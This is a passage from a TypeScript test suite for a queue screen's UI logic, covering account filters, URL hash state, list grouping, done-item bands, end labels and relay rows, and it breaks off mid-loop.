      const loaded = { ...withList(queue, row.open), filter: row.filter, done: { ...queue.done, thread: { ...queue.done.thread, items: row.done } } };
      const [card] = findNodes(render("QueueListQ", { queue: loaded }), (node) => node.props?.atom === "Card");
      const count = (slot: string, atom: string) => findNodes(renderScreen(card?.props[slot]) as RenderedNode, (node) => node.props?.atom === atom).length;
      assert.deepEqual([count("bar", "FilterBar"), count("right", "FilterTrigger")], row.hasFilter ? [1, 1] : [0, 0]);
    });
  }

  // the phone's head glyph is the bar's trigger in its icon form: the same axis, value and options, the value word only while applied
  const glyphRows = [
    { name: "at defaults the head glyph names All and draws no value word", filter: { profile: "" }, value: "All", isApplied: false },
    { name: "a chosen account's head glyph names it and draws its word", filter: { profile: "personal" }, value: "personal", isApplied: true },
  ];
  for (const row of glyphRows) {
    test(`the list card: ${row.name}`, () => {
      const { queue } = buildQueue();
      const [card] = findNodes(render("QueueListQ", { queue: { ...withList(queue, items), filter: row.filter } }), (node) => node.props?.atom === "Card");
      const [glyph] = findNodes(renderScreen(card?.props.right) as RenderedNode, (node) => node.props?.atom === "FilterTrigger");
      const { axis, value, icon, isApplied } = glyph?.props ?? {};
      assert.deepEqual({ axis, value, icon, isApplied }, { axis: "Account", value: row.value, icon: "filter", isApplied: row.isApplied });
    });
  }

  test("Reset filters returns the account to All", () => {
    const { bar, picks } = renderBar({ profile: "personal" });
    (bar?.props.onReset as () => void)();
    assert.deepEqual(getPlain(picks), [{ profile: "" }]);
  });

  test("a chosen value no loaded item carries stays an option, so its trigger still names it", () => {
    const { triggers } = renderBar({ profile: "archived" });
    assert.equal(triggers.Account?.value, "archived");
    assert.ok((triggers.Account?.options as Array<{ key: string }>).some((option) => option.key === "archived"));
  });
});

describe("filter state in the hash", () => {
  const load = async (hash: string) => {
    const location = { hash };
    const module = (await loadScreenModule(QUEUE_SRC, {
      URLSearchParams,
      window: { UI: uiStub(), location, history: { replaceState: (_state: unknown, _title: string, url: string) => { location.hash = url; } } },
    })) as ScreenModule;
    return { module, location };
  };
  const rows = [
    { name: "the account round-trips through the screen query", start: "#queue", filter: { profile: "work-dev" }, hash: "#queue?profile=work-dev" },
    { name: "defaults leave a bare screen hash and read back as defaults", start: "#queue?profile=personal", filter: { profile: "" }, hash: "#queue" },
  ];
  for (const row of rows) {
    test(row.name, async () => {
      const { module, location } = await load(row.start);
      (module.setFilterHashQ as (filter: unknown) => void)(row.filter);
      assert.ok(row.hash === undefined ? location.hash.startsWith("#queue") : location.hash === row.hash, location.hash);
      assert.deepEqual(getPlain((module.getFilterFromHashQ as () => unknown)()), row.filter);
    });
  }

  // one hash writer merges every key → a filter write never erases the selected item or the ticks (spec §4.3 → Selection)
  const mergeRows = [
    { name: "a filter write keeps the selected item and the ticks", start: "#queue?item=41&to=a,b", patch: { profile: "work-dev" }, expected: { profile: "work-dev", item: "41", to: "a,b" } },
    { name: "an item write keeps the filter and the ticks", start: "#queue?profile=personal&to=s1", patch: { item: "7" }, expected: { profile: "personal", item: "7", to: "s1" } },
    { name: "an emptied key leaves the hash and the others stay", start: "#queue?item=7&profile=personal", patch: { item: "" }, expected: { profile: "personal", item: "", to: "" } },
  ];
  for (const row of mergeRows) {
    test(row.name, async () => {
      const { module, location } = await load(row.start);
      (module.setHashStateQ as (patch: unknown) => void)(row.patch);
      assert.ok(location.hash.startsWith("#queue"), location.hash);
      assert.deepEqual(getPlain((module.getHashStateQ as () => unknown)()), row.expected);
    });
  }

  // Orders is always open and the ticks are the one selection (spec §9.1, §9.2)
  // → an old link's view= or session= names no state, and the first write leaves it out
  const oldLinks = [
    { name: "an old link's view= opens nothing and leaves the hash at the first write", start: "#queue?view=orders&item=41" },
    { name: "an old link's session= scopes nothing and leaves the hash at the first write", start: "#queue?session=s1&item=41" },
  ];
  for (const row of oldLinks) {
    test(row.name, async () => {
      const { module, location } = await load(row.start);
      assert.deepEqual(getPlain((module.getFilterFromHashQ as () => unknown)()), { profile: "" });
      (module.setHashStateQ as (patch: unknown) => void)({ item: "" });
      assert.equal(location.hash, "#queue");
    });
  }
});

describe("list groups", () => {
  const harbor = buildSession({ id: "a1", name: "harbor" });
  const meadow = buildSession({ id: "b2", name: "meadow" });
  const order = (id: number, session: unknown, sendId: string | null, answeredAt = "2026-11-12T12:20:00.000Z") =>
    buildItem({ id, kind: "message", status: "delivered", body: "rebase", answeredAt, sendId, session });
  const getShape = (items: unknown[]) =>
    call<Array<{ key: string; label: string; rows: Array<{ id: number; copies: Array<{ id: number }> }> }>>("getGroupsQ", items)
      .map((group) => ({ key: group.key, rows: group.rows.map((row) => [row.id, row.copies.map((copy) => copy.id)]) }));

  // layout §6 → Order: In delivery reads newest post first like the Done bands; the open bands keep the server's queue order
  test("open decisions, then open reports, each in server order, then In delivery newest post first, and an empty group is left out", () => {
    const at = (minutesAgo: number) => new Date(Date.parse("2026-11-13T06:00:00.000Z") - minutesAgo * 60_000).toISOString();
    const items = [
      buildItem({ id: 1, kind: "report" }),
      buildItem({ id: 2, status: "answered", askedAt: at(42) }),
      buildItem({ id: 3, askedAt: at(9) }),
      buildItem({ id: 4, kind: "report", status: "answered", askedAt: at(3) }),
      buildItem({ id: 5, askedAt: at(2) }),
      buildItem({ id: 6, kind: "relay", status: "answered", askedAt: at(120), sendId: "s-6" }),
      buildItem({ id: 7, kind: "message", status: "delivered", askedAt: at(2), sendId: "s-7" }),
    ];
    assert.deepEqual(getShape(items), [
      { key: "decisions", rows: [[3, [3]], [5, [5]]] },
      { key: "reports", rows: [[1, [1]]] },
      { key: "inDelivery", rows: [[7, [7]], [4, [4]], [2, [2]], [6, [6]]] },
    ]);
    assert.deepEqual(getShape([buildItem({ id: 9, kind: "report" })]).map((group) => group.key), ["reports"]);
  });

  const foldRows = [
    { name: "the copies of one send fold into one row under its lowest id", items: [order(12, meadow, "s-1"), order(11, harbor, "s-1"), order(13, harbor, "s-2")], expected: [[11, [11, 12]], [13, [13]]] },
    { name: "copies with no send id fold by equal time and text", items: [order(21, harbor, null), order(22, meadow, null), order(23, meadow, null, "2026-11-12T12:21:00.000Z")], expected: [[21, [21, 22]], [23, [23]]] },
  ];
  for (const row of foldRows) test(row.name, () => assert.deepEqual(getShape(row.items)[0]?.rows, row.expected));
});

// spec §4.6 (One list): the history read's decisions and reports no longer open, under Done bands below the open ones, on the list's own rows and sheet
describe("done items in the one list", () => {
  const atrium = buildSession({ id: "c3", name: "atrium" });
  const record = (route: string) => ({ route, signal: "fetch_metadata" });
  const answered = { answeredAt: "2026-11-19T05:30:00.000Z", closedAt: "2026-11-19T05:30:00.000Z" };
  const doneReport = (overrides: Record<string, unknown> = {}) =>
    buildItem({ id: 806, kind: "report", title: "Deploy 65 finished", options: [], status: "seen", closedAt: "2026-11-19T05:30:00.000Z", session: atrium, ...overrides });
  const doneDecision = (overrides: Record<string, unknown> = {}) =>
    buildItem({ id: 812, status: "delivered", answer: { code: "R1", text: null }, answerRecord: record("answer"), ...answered, ...overrides });

  // KST days: 2026-11-18T15:30Z is Nov 19 00:30 → Today beside Nov 19 14:30; Nov 18 → Yesterday; older → its month and day
  test("each row stands in the band of its end's day, in the read's order, one item a row", () => {
    const items = [
      doneReport({ id: 5, closedAt: "2026-11-19T05:30:00.000Z" }),
      doneReport({ id: 4, closedAt: "2026-11-18T15:30:00.000Z" }),
      doneReport({ id: 3, closedAt: "2026-11-18T03:00:00.000Z" }),
      doneReport({ id: 2, closedAt: "2026-11-16T10:00:00.000Z" }),
      doneReport({ id: 1, closedAt: "2026-11-16T09:00:00.000Z" }),
    ];
    const rows = items.map((item) => call("getSingleRowQ", item));
    const groups = call<Array<{ label: string; rows: Array<{ id: number; copies: unknown[]; isDone: boolean }> }>>("getDoneGroupsQ", rows, new Date("2026-11-19T06:00:00.000Z"));
    assert.deepEqual(groups.map((group) => [group.label, group.rows.map((row) => [row.id, row.copies.length, row.isDone])]), [
      ["Today", [[5, 1, true], [4, 1, true]]],
      ["Yesterday", [[3, 1, true]]],
      ["Nov 16", [[2, 1, true], [1, 1, true]]],
    ]);
  });

  const removed = { status: "withdrawn", withdrawReason: "owner_removed", ownerWithdrawnAt: "2026-11-20T01:15:00.000Z" };
  const sentOnTo = (toId: number) => ({ ...removed, withdrawReason: "owner_sent_on", sentOn: { fromId: null, toId } });
  test("an item the owner removed stands in the day of the removal, not of its answer", () => {
    const rows = [doneDecision(removed), doneReport()].map((item) => call("getSingleRowQ", item));
    const groups = call<Array<{ label: string; rows: Array<{ id: number }> }>>("getDoneGroupsQ", rows, new Date("2026-11-20T06:00:00.000Z"));
    assert.deepEqual(groups.map((group) => [group.label, group.rows.map((row) => row.id)]), [["Today", [812]], ["Yesterday", [806]]]);
  });

  // spec §4.6 → How it ended: the owner's own end first, then an answer on the page, whatever status followed it; the tag column says
  // how it ended, its title where, and the fact column names the kind
  const ends = [
    { name: "an option picked on the page reads its code, its title the route", item: doneDecision(), end: { text: "Answer R1", title: "Answered" }, kind: "Decision" },
    { name: "free text alone reads Answered", item: doneDecision({ answer: { code: null, text: "R2로 가되" } }), end: { text: "Answered", title: "Answered" }, kind: "Decision" },
    { name: "an answer sent as a message names that route", item: doneDecision({ answer: { code: "R2", text: null }, answerRecord: record("message") }), end: { text: "Answer R2", title: "Sent as a message" }, kind: "Decision" },
    { name: "a decision withdrawn after its answer keeps its answer", item: doneDecision({ status: "withdrawn" }), end: { text: "Answer R1", title: "Answered" }, kind: "Decision" },
    { name: "an answer outside the page reads Answered with where", item: doneDecision({ status: "answered", answer: { code: null, text: null }, answerRecord: null, isAnsweredOutside: true }), end: { text: "Answered", title: "Answered outside the Queue page." }, kind: "Decision" },
    { name: "a report replied to reads Replied", item: doneReport({ status: "delivered", answerRecord: record("reply"), ...answered }), end: { text: "Replied" }, kind: "Report" },
    { name: "a report marked read reads Read", item: doneReport(), end: { text: "Read" }, kind: "Report" },
    { name: "a withdrawn report says the session withdrew it", item: doneReport({ status: "withdrawn" }), end: { text: "Withdrawn", word: "Withdrawn by the session" }, kind: "Report" },
    { name: "a closed permission prompt says the monitor withdrew it", item: doneReport({ status: "withdrawn", withdrawReason: "prompt_closed" }), end: { text: "Withdrawn", word: "Withdrawn by the monitor" }, kind: "Report" },
    { name: "a decision the owner removed unanswered says who removed it", item: doneDecision({ ...removed, answer: { code: null, text: null }, answeredAt: null, answerRecord: null }), end: { text: "Removed", word: "Removed by you" }, kind: "Decision" },
    { name: "a removed answer reads Removed, never the answer nobody got", item: doneDecision(removed), end: { text: "Removed", word: "Removed by you" }, kind: "Decision" },
    { name: "an answer sent on names the item it went on as", item: doneDecision(sentOnTo(52)), end: { text: "Sent on", word: "Sent to another session as #52" }, kind: "Decision" },
    { name: "a reply sent on names the item it went on as", item: doneReport({ answerRecord: record("reply"), ...answered, ...sentOnTo(53) }), end: { text: "Sent on", word: "Sent to another session as #53" }, kind: "Report" },
  ];
  for (const row of ends) {
    test(`how it ended: ${row.name}`, () => {
      assert.deepEqual(
        [call("getEndQ", row.item), call("getRowCellsQ", { item: row.item, copies: [row.item], isDone: true }, false)],
        [row.end, { tags: [row.end], fact: row.kind, extras: [] }],
      );
    });
  }

  test("a done row draws how it ended as plain text in the tag cell with no hover, its kind in the fact cell, ages from its end, and its name says who withdrew it once", () => {
    const item = doneReport({ status: "withdrawn", askedAt: "2026-11-10T06:12:43.518Z" });
    const tree = render("QueueRowQ", { row: { id: item.id, item, copies: [item], isDone: true }, isSelected: false, cols: ["tag", "fact"], view: { isNameShown: true, isAccountShown: false, tabStopId: item.id }, onSelect: () => undefined, onOrder: () => undefined });
    const [row] = findNodes(tree, (node) => node.props?.role === "option");
    const [tag] = byClass(tree, "queue-row-tag");
    const [fact] = byClass(tree, "queue-row-fact");
    const [age] = byClass(tree, "queue-row-age");
    const label = String(row?.props["aria-label"]);
    assert.deepEqual(
      [collectText(tag as RenderedNode), findNodes(tag as RenderedNode, (node) => node.props?.atom === "Badge").length, byClass(tag as RenderedNode, "queue-row-kind")[0]?.props.title, collectText(fact as RenderedNode), fact?.props.title, age?.props.title],
      ["Withdrawn", 0, undefined, "Report", undefined, "11-19 14:30"],
    );
    assert.match(label, new RegExp(`^#${item.id}, Report from atrium \\(self-named\\): Deploy 65 finished, Withdrawn by the session, ended \\S+ ago$`));
  });

  test("the done read asks the history read for kind item, scoped by the ticks and the account", async () => {
    const urls: string[] = [];
    const module = (await loadScreenModule(QUEUE_SRC, { URLSearchParams, window: { UI: uiStub() }, fetch: async (url: string) => { urls.push(url); return { status: 200, json: async () => ({ items: [], nextCursor: null }) }; } })) as ScreenModule;
    await (module.getThreadQ as (deps: unknown) => Promise<void>)({ ids: [SESSION_ID], before: null, setThread: () => undefined, kind: "item", profile: "personal" });
    assert.deepEqual(Object.fromEntries(new URL(urls[0] as string, "http://monitor").searchParams), { limit: "30", kind: "item", sessionIds: SESSION_ID, profile: "personal" });
  });

  const pebble = buildSession({ id: "d4", name: "pebble", profileLabel: "personal" });
  const open = (id: number, overrides: Record<string, unknown> = {}) => buildItem({ id, ...overrides });
  const getGroups = (items: unknown[], done: unknown[], filter: Record<string, string> = { profile: "" }, ids: string[] = []) =>
    call<Array<{ key: string; isDone?: boolean; label: string; rows: Array<{ id: number; item: { status: string } }> }>>("getListGroupsQ", items, { done: { items: done, nextCursor: null }, relays: { items: [], refusals: [], nextCursor: null } }, filter, ids);

  test("every open band stands above every Done band, and an item both reads return is drawn once, in its open band", () => {
    const items = [open(1, { kind: "report" }), open(2), open(3, { status: "answered", ...answered })];
    const done = [doneDecision({ id: 3 }), doneReport(), doneDecision({ closedAt: "2026-11-12T05:30:00.000Z" })];
    const rows = getGroups(items, done).flatMap((group) => group.rows.map((row) => [group.isDone === true, row.id]));
    assert.deepEqual(rows, [[false, 2], [false, 1], [false, 3], [true, 806], [true, 812]]);
  });

  // spec §4.6 → Ticks and the Account filter act on both parts at once
  const scopes = [
    { name: "nothing ticked and every account → both parts whole", filter: { profile: "" }, ids: [], expected: [1, 2, 806, 807] },
    { name: "a tick scopes both parts to its session", filter: { profile: "" }, ids: ["d4"], expected: [2, 807] },
    { name: "a tick with no open item leaves its done ones alone", filter: { profile: "" }, ids: ["c3"], expected: [806] },
    { name: "an account scopes both parts to it", filter: { profile: "personal" }, ids: [], expected: [2, 807] },
  ];
  for (const row of scopes) {
    test(`the list's scope: ${row.name}`, () => {
      const groups = getGroups([open(1), open(2, { session: pebble })], [doneReport(), doneReport({ id: 807, session: pebble })], row.filter, row.ids);
      assert.deepEqual(groups.flatMap((group) => group.rows.map((row) => row.id)), row.expected);
    });
  }

  // the list order is the step order: ↓, J and the sheet's next pass from the last open row to the first done one
  test("the list keys and the sheet's stepping cross from the last open row to the first done row and back", () => {
    const groups = getGroups([open(1), open(2, { kind: "report" })], [doneReport(), doneDecision()]);
    const rows = call<unknown[]>("getRowsQ", groups);
    const steps = call<{ nextId: number; count: number }>("getStepsQ", groups, 2, -1);
    const back = call<{ prevId: number }>("getStepsQ", groups, 806, -1);
    assert.deepEqual([call("getKeyedRowIdQ", rows, 2, "ArrowDown"), call("getKeyedRowIdQ", rows, 806, "ArrowUp"), steps.nextId, back.prevId, steps.count], [806, 2, 806, 2, 4]);
  });

  test("after an act the next open item takes the sheet, never a done one", () => {
    const groups = getGroups([open(1), open(2)], [doneReport(), doneDecision()]);
    const items = call<Array<{ item: unknown }>>("getRowsQ", groups).map((row) => row.item);
    assert.deepEqual([call("getNextAwaitingIdQ", items, 2), call("getNextAwaitingIdQ", items.filter((item) => (item as { id: number }).id !== 1), 2)], [1, null]);
  });

  // an open item on the sheet that the session ends meanwhile → its sheet says it left, never a done sheet over the open copy it holds
  test("an open item that leaves while on the sheet keeps the left sheet when its done row arrives", () => {
    const { queue } = buildQueue();
    const held = open(3);
    const groups = getGroups([], [doneDecision({ id: 3, status: "withdrawn" })]);
    const sheet = call("getSheetStateQ", groups, "3", { item: held, copies: [held] });
    const [shown] = findNodes(render("QueueSheetQ", { queue: { ...queue, groups, sheet } }), (node) => node.type === "ItemSheetQ");
    assert.deepEqual([(sheet as { kind: string }).kind, shown?.props.hasLeft, shown?.props.isDone], ["left", true, false]);
  });

  // spec §4.2 → Column rule: a band draws the tag and fact columns only while one of its loaded rows fills them; the fact cell sits on every row, the tag cell only on a row with a tag (an untagged row's title takes its width)
  const bandColumns = [
    { name: "open reports fill neither, so their band draws neither", items: [open(1, { kind: "report" }), open(2, { kind: "report" })], done: [], cols: "" },
    { name: "decisions with no Approval fill the fact alone", items: [open(1), open(2)], done: [], cols: "fact" },
    { name: "one Approval opens the tag column, drawn on the tagged row alone", items: [open(1, { isApprovalClass: true }), open(2)], done: [], cols: "tag fact", tagged: 1 },
    { name: "a Done band's rows fill both", items: [], done: [doneReport(), doneDecision()], cols: "tag fact" },
  ];
  for (const row of bandColumns) {
    test(`band columns: ${row.name}`, () => {
      const [group] = getGroups(row.items, row.done);
      const { queue } = buildQueue();
      const tree = render("QueueGroupQ", { group, queue, view: { isNameShown: true, isAccountShown: false, tabStopId: 1 } });
      const [band] = findNodes(tree, (node) => node.props?.role === "group");
      const drawn = (name: string) => (row.cols.split(" ").includes(name) ? group!.rows.length : 0);
      assert.deepEqual(
        [band?.props["data-cols"], byClass(tree, "queue-row-tag").length, byClass(tree, "queue-row-fact").length],
        [row.cols, row.tagged ?? drawn("tag"), drawn("fact")],
      );
    });
  }

  test("a Done band reads Done and its day in the count's place, and names its group Done, Today", () => {
    const groups = getGroups([], [doneReport({ closedAt: new Date().toISOString() })]);
    const { queue } = buildQueue();
    const tree = render("QueueGroupQ", { group: groups[0], queue, view: { isNameShown: true, isAccountShown: false, tabStopId: 806 } });
    const [group] = findNodes(tree, (node) => node.props?.role === "group");
    const [band] = byClass(tree, "queue-band");
    assert.deepEqual(
      [group?.props["aria-label"], collectText(band as RenderedNode), findNodes(band as RenderedNode, (node) => node.props?.atom === "Badge").length, collectText(byClass(tree, "queue-band-day")[0] as RenderedNode)],
      ["Done, Today", "Done Today", 0, "Today"],
    );
  });

  // the queue as useQueueStateQ hands it to the list: its open read, its done read, and the one list's bands
  const listQueue = (items: unknown[], thread: Record<string, unknown> = {}, extra: Record<string, unknown> = {}, relayThread: Record<string, unknown> = {}) => {
    const { queue, calls } = buildQueue({ loadMore: () => calls.push(["loadMore"]) });
    const done = { ...queue.done, thread: { ...queue.done.thread, ...thread } };
    const relays = { ...queue.relays, thread: { ...queue.relays.thread, ...relayThread } };
    const base = { ...withList(queue, items), done, relays, ...extra };
    const groups = getGroups(items, done.thread.items as unknown[]);
    return { queue: { ...base, groups, sheet: getSheet(groups, ""), selectedId: null }, calls };
  };
  const bodyOf = (queue: { list: { data: { items: unknown[] } | null } }) => render("ListBodyQ", { queue, items: queue.list.data?.items ?? [] });
  const getBody = (tree: RenderedNode) => ({
    rows: findNodes(tree, (node) => node.type === "QueueRowQ").map((node) => (node.props.row as { id: number }).id),
    loading: findNodes(tree, (node) => node.props?.atom === "LoadingPlaceholder").map((node) => node.props.label),
    empty: findNodes(tree, (node) => node.props?.atom === "EmptyState").map((node) => node.props.message),
    failures: findNodes(tree, (node) => node.type === "QueueFailureQ").length,
  });
  const FAILURE = { sentence: "The queue could not be read.", next: "Retry.", detail: "503" };

  // spec §4.6 → States
  const states = [
    { name: "open and handled items → the open rows, then the done rows", items: [open(1)], thread: { items: [doneReport()] }, expected: { rows: [1, 806], loading: [], empty: [], failures: 0 } },
    { name: "no open item, handled ones → the done rows from the top", items: [], thread: { items: [doneReport()] }, expected: { rows: [806], loading: [], empty: [], failures: 0 } },
    { name: "open items, none handled → the open rows, nothing under them", items: [open(1)], thread: {}, expected: { rows: [1], loading: [], empty: [], failures: 0 } },
    { name: "the first done read in flight → the queue loading, though open rows are read", items: [open(1)], thread: { status: "loading", hasRead: undefined }, expected: { rows: [], loading: ["the queue"], empty: [], failures: 0 } },
    { name: "a later done read in flight → the rows stay", items: [open(1)], thread: { status: "loading", items: [doneReport()] }, expected: { rows: [1, 806], loading: [], empty: [], failures: 0 } },
    { name: "nothing in either part → the empty queue", items: [], thread: {}, expected: { rows: [], loading: [], empty: ["Nothing is waiting for you"], failures: 0 } },
    { name: "the done read failed → the open rows stay", items: [open(1)], thread: { status: "error", hasRead: undefined, error: FAILURE }, expected: { rows: [1], loading: [], empty: [], failures: 0 } },
    { name: "the first relay read in flight → the queue loading, though both other reads are in", items: [open(1)], thread: { items: [doneReport()] }, relays: { status: "loading", hasRead: undefined }, expected: { rows: [], loading: ["the queue"], empty: [], failures: 0 } },
  ];
  for (const row of states) {
    test(`the one list: ${row.name}`, () => assert.deepEqual(getBody(bodyOf(listQueue(row.items, row.thread, {}, row.relays).queue)), row.expected));
  }

  test("the empty queue says so in its title, over one sentence on what fills it", () => {
    const [empty] = findNodes(bodyOf(listQueue([], {}).queue), (node) => node.props?.atom === "EmptyState");
    assert.deepEqual([empty?.props.message, empty?.props.hint], ["Nothing is waiting for you", "An item appears here when a session asks for you."]);
  });

  test("the head counts the open items alone: 0 waiting while only done rows show", () => {
    const [card] = findNodes(render("QueueListQ", { queue: listQueue([], { items: [doneReport()] }).queue }), (node) => node.props?.atom === "Card");
    assert.equal(card?.props.sub, "0 waiting");
  });

  test("the open read failed with nothing loaded → the in-card error, whose Retry reads both parts", () => {
    const { queue, calls } = listQueue([], {}, { list: { status: "error", data: null, error: FAILURE, readAt: null, newIds: [] } });
    const [failure] = findNodes(bodyOf(queue), (node) => node.type === "QueueFailureQ");
    (failure?.props.onRetry as () => void)();
    assert.deepEqual(getPlain(calls), [["reload"], ["readDone"], ["readRelays"]]);
  });

  // spec §4.6 → More handled items: one line after the last row — the open read's next page first, then the done read's 30
  const listEnds = [
    { name: "the open read has more → Show more reads its next page", nextCursor: 9, thread: { items: [doneReport()], nextCursor: "1:1" }, expected: { more: [["loadMore"]], text: "Show more" } },
    { name: "the open read whole, the done read has more → Show more reads the next done page", nextCursor: null, thread: { items: [doneReport()], nextCursor: "1:1" }, expected: { more: [["moreDone"]], text: "Show more" } },
    { name: "a done page in progress → Loading…", nextCursor: null, thread: { status: "loading", items: [doneReport()], nextCursor: "1:1" }, expected: { more: [], text: "Loading…" } },
    { name: "200 done items loaded with more behind them → only the newest show", nextCursor: null, thread: { items: Array.from({ length: 200 }, (_, index) => doneReport({ id: index + 2 })), nextCursor: "1:1" }, expected: { more: [], text: "Showing the 200 most recent" } },
    { name: "the done read failed → its warning and a Retry that reads it again", nextCursor: null, thread: { status: "error", error: FAILURE }, expected: { more: [["readDone"]], text: "⚠ Done items could not be read. Retry" } },
    { name: "both reads whole → no line", nextCursor: null, thread: { items: [doneReport()] }, expected: { more: [], text: "" } },
  ];
  for (const row of listEnds) {
    test(`the list's end: ${row.name}`, () => {
      const { queue, calls } = listQueue([open(1)], row.thread);
      const tree = render("ListEndQ", { queue: { ...queue, list: { ...queue.list, data: { ...queue.list.data, nextCursor: row.nextCursor } } } });
      for (const button of findNodes(tree, (node) => node.type === "button")) (button.props.onClick as (() => void) | undefined)?.();
      assert.deepEqual({ more: getPlain(calls), text: collectText(tree).replace(/\s+/g, " ") }, row.expected);
    });
  }

  test("the card foot holds the status line alone, whatever is behind the list", () => {
    const { queue } = listQueue([open(1)], { items: [doneReport()], nextCursor: "1:1" });
    const tree = render("ListFootQ", { queue: { ...queue, list: { ...queue.list, data: { ...queue.list.data, nextCursor: 9 } } } });
    assert.deepEqual([findNodes(tree, (node) => node.type === "ShowMoreQ" || node.type === "button").length, findNodes(tree, (node) => node.props?.role === "status").length], [0, 1]);
  });

  // spec §4.6: a done item's sheet is read-only — its answer shown, no composer, the foot how and when it ended
  const sheets = [
    { name: "an answered decision shows its answer, its foot the answer and its end", item: doneDecision(), kind: "Decision", foot: "Answer R1 · Nov 19 14:30", hasAnswer: true },
    { name: "a read report shows its text, its foot Read and its end", item: doneReport(), kind: "Report", foot: "Read · Nov 19 14:30", hasAnswer: false },
    { name: "a decision withdrawn before any answer shows its question, no answer, its foot who withdrew it and its end", item: doneDecision({ status: "withdrawn", answer: null, answeredAt: null, answerRecord: null }), kind: "Decision", foot: "Withdrawn by the session · Nov 19 14:30", hasAnswer: false },
    { name: "a removed answer stays readable to the owner, its foot who removed it and when", item: doneDecision(removed), kind: "Decision", foot: "Removed by you · Nov 20 10:15", hasAnswer: true },
    { name: "an answer sent on stays readable to the owner, its foot the new item and when", item: doneDecision(sentOnTo(52)), kind: "Decision", foot: "Sent to another session as #52 · Nov 20 10:15", hasAnswer: true },
  ];
  for (const row of sheets) {
    test(`the done sheet: ${row.name}`, () => {
      const tree = renderSheet({ item: row.item, queue: buildQueue().queue, cliPath: CLI_PATH, isDone: true });
      const [foot] = byClass(tree, "card-foot");
      const [kind] = findNodes(byClass(tree, "queue-sheet-head")[0] as RenderedNode, (node) => node.props?.atom === "Badge");
      assert.deepEqual(
        [collectText(foot as RenderedNode), findNodes(foot as RenderedNode, (node) => node.type === "button" || node.type === "ComposerQ").length, collectText(kind as RenderedNode), collectText(tree).includes("Your answer")],
        [row.foot, 0, row.kind, row.hasAnswer],
      );
    });
  }

  // an answered item on its way: a foot only while it holds an act or an error → never an empty band under the body
  const answeredFeet = [
    { name: "nothing to resend and no error draws no foot", item: { status: "answered" }, error: null, foot: [] },
    { name: "a Resend draws the foot with its button", item: { status: "unacked", canResend: true }, error: null, foot: ["Resend answer"] },
    { name: "an allowed removal draws the foot with its button", item: { status: "answered", canRemove: true }, error: null, foot: ["Remove"] },
    { name: "every act the server allows stands in the foot, the resend last", item: { status: "unacked", canResend: true, canRemove: true, canSendOn: true }, error: null, foot: ["Remove Send to another session Resend answer"] },
    { name: "a failed send draws the foot with its error", item: { status: "answered" }, error: "The answer was not sent.", foot: ["The answer was not sent."] },
  ];
  for (const row of answeredFeet) {
    test(`the sheet of an answered decision: ${row.name}`, () => {
      const { queue } = buildQueue();
      const item = buildItem({ answer: { code: "R1" }, answeredAt: "2026-11-12T12:26:40.118Z", ...row.item });
      const tree = renderSheet({ item, queue: { ...queue, busy: row.error === null ? new Map() : getRefusedBusy(item.id, row.error) } });
      assert.deepEqual(byClass(tree, "card-foot").map((foot) => collectText(foot).replace(/^\W+/, "").trim()), row.foot);
    });
  }

  test("the sheet of an item that ended as the owner's act was refused keeps the refusal under its end", () => {
    const message = "Refused: this item is already delivered, seen or withdrawn.";
    const item = doneDecision();
    const tree = renderSheet({ item, queue: { ...buildQueue().queue, busy: getRefusedBusy(item.id, message) }, cliPath: CLI_PATH, isDone: true });
    const alerts = findNodes(byClass(tree, "card-foot")[0] as RenderedNode, (node) => node.type === "p" && node.props.role === "alert");
    assert.deepEqual(alerts.map((alert) => collectText(alert).endsWith(message)), [true]);
  });
});

// layout §1, §6 → Order, Ticks: the Done part merges the item thread and the relay thread, each paged by its own cursor
describe("relays in the Done part", () => {
  const relays = getRelayThreadFixture();
  const [REFUSAL] = relays.refusals;
  const atMinutes = (minutes: number) => new Date(FIXTURE_NOW - minutes * 60_000).toISOString();
  // a history cursor: its row's time in epoch microseconds, then its id
  const cursorAt = (minutes: number, id: number) => `${(FIXTURE_NOW - minutes * 60_000) * 1000}:${id}`;
  const ended = (id: number, minutes: number, kind = "report") => buildItem({ id, kind, status: "seen", options: [], closedAt: atMinutes(minutes) });
  const thread = (overrides: Record<string, unknown> = {}) => ({ status: "ready", hasRead: true, items: [], refusals: [], nextCursor: null, refusalCutAt: null, error: null, ...overrides });
  // a report ended 200 minutes ago and a decision 30 hours ago, beside the fixture's sends (4 h and 27 h ago, one at 2 h still on its way) and its refusal (3 h ago)
  const doneRead = (overrides: Record<string, unknown> = {}) => thread({ items: [ended(806, 200), ended(812, 30 * 60, "decision")], ...overrides });
  const relayRead = (overrides: Record<string, unknown> = {}) => thread({ items: relays.items, refusals: relays.refusals, ...overrides });
  type Row = { id: number | string; refusal?: { reason: string }; item?: { sendId: string | null }; copies: unknown[] };
  const getGroups = (open: unknown[], reads: Record<string, unknown>, ids: string[] = []) =>
    call<Array<{ isDone?: boolean; rows: Row[] }>>("getListGroupsQ", open, reads, { profile: "" }, ids);
  const named = (row: Row) => (row.refusal ? `refused ${row.refusal.reason}` : row.id);
  const getDoneBands = (open: unknown[], reads: Record<string, unknown>, ids: string[] = []) =>
    getGroups(open, reads, ids).filter((group) => group.isDone).map((group) => group.rows.map(named));

  test("Done rows run newest last act first across both reads, banded by the day of that act: an item's end, a send's send, a refusal's time", () => {
    assert.deepEqual(getDoneBands([], { done: doneRead(), relays: relayRead() }), [["refused pair_cap", 806, 412], [398, 812]]);
  });

  // one send, one row: the open part draws it first, and a send with a copy on its way is never in Done
  const onWay = relays.items.map((copy) => (copy.id === 413 ? { ...copy, status: "answered", relay: { ...copy.relay!, lapsedAt: null } } : copy));
  // the owner list leaves a redacted copy out → the sends it would hold, the fixture's redacted one on its way set apart
  const kept = (items: typeof relays.items) => items.filter((copy) => copy.relay!.redaction === null);
  const sends = [
    { name: "a send with a copy on its way is drawn in the open part alone", open: onWay.filter((copy) => copy.id === 413), relayItems: kept(onWay), expected: [[false, "forwarded"], [true, "received"]] },
    { name: "an ended send the open read still holds stays in the open part", open: relays.items.filter((copy) => copy.id === 412), relayItems: kept(relays.items), expected: [[false, "forwarded"], [true, "received"]] },
    { name: "a send the relay read shows on its way and the open read no longer holds stays in the open part alone", open: [], relayItems: kept(onWay), expected: [[false, "forwarded"], [true, "received"]] },
    { name: "a redacted send on its way, which the open list leaves out, is drawn under In delivery from the relay read", open: [], relayItems: relays.items, expected: [[false, "redacted"], [true, "forwarded"], [true, "received"]] },
  ];
  const sendNames = new Map(relays.items.map((copy) => [copy.sendId, copy.id >= 415 ? "redacted" : copy.id >= 412 ? "forwarded" : "received"]));
  for (const row of sends) {
